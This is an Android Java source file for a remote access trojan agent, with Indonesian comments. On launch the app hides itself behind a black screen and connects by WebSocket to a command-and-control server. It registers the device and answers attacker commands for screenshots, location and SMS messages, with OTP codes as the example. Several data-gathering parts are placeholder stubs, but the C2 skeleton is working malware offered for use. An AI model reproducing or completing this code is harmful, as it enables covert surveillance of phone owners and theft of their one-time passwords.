package com.noxva.agent;

import android.os.Bundle;
import android.util.Base64;
import android.util.Log;
import androidx.appcompat.app.AppCompatActivity;
import okhttp3.*;
import org.json.JSONObject;
import java.io.IOException;

public class MainActivity extends AppCompatActivity {
    private WebSocket webSocket;
    private final String C2_URL = "ws://YOUR_IP_SERVER:3000/rat"; // GANTI IP SERVER
    private String deviceId = "android_" + System.currentTimeMillis();
    private OkHttpClient client = new OkHttpClient();

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        // Jangan setContentView agar layar hitam (background)
        connectToC2();
    }

    private void connectToC2() {
        Request request = new Request.Builder().url(C2_URL).build();
        webSocket = client.newWebSocket(request, new WebSocketListener() {
            @Override
            public void onOpen(WebSocket webSocket, Response response) {
                try {
                    JSONObject reg = new JSONObject();
                    reg.put("type", "register");
                    reg.put("deviceId", deviceId);
                    reg.put("model", android.os.Build.MODEL);
                    reg.put("androidVer", android.os.Build.VERSION.RELEASE);
                    reg.put("battery", 85); // Bisa didapat via BatteryManager
                    reg.put("isRooted", false);
                    webSocket.send(reg.toString());
                } catch (Exception e) { Log.e("C2", "Register error", e); }
            }

            @Override
            public void onMessage(WebSocket webSocket, String text) {
                try {
                    JSONObject cmd = new JSONObject(text);
                    String action = cmd.getString("action");
                    executeCommand(action, webSocket);
                } catch (Exception e) { Log.e("C2", "Cmd error", e); }
            }
        });
    }

    private void executeCommand(String action, WebSocket ws) {
        try {
            JSONObject response = new JSONObject();
            response.put("type", "response");
            response.put("deviceId", deviceId);
            response.put("action", action);

            if (action.equals("screenshot")) {
                // Logika mengambil screenshot (butuh MediaProjection API)
                response.put("data", "BASE64_IMAGE_STRING");
            } else if (action.equals("location")) {
                JSONObject loc = new JSONObject();
                loc.put("lat", -6.200000);
                loc.put("lng", 106.816666);
                response.put("data", loc);
            } else if (action.equals("sms")) {
                // Logika membaca SMS
                response.put("data", "[{from: '123', body: 'OTP 1234'}]");
            }
            ws.send(response.toString());
        } catch (Exception e) { Log.e("C2", "Exec error", e); }
    }
}
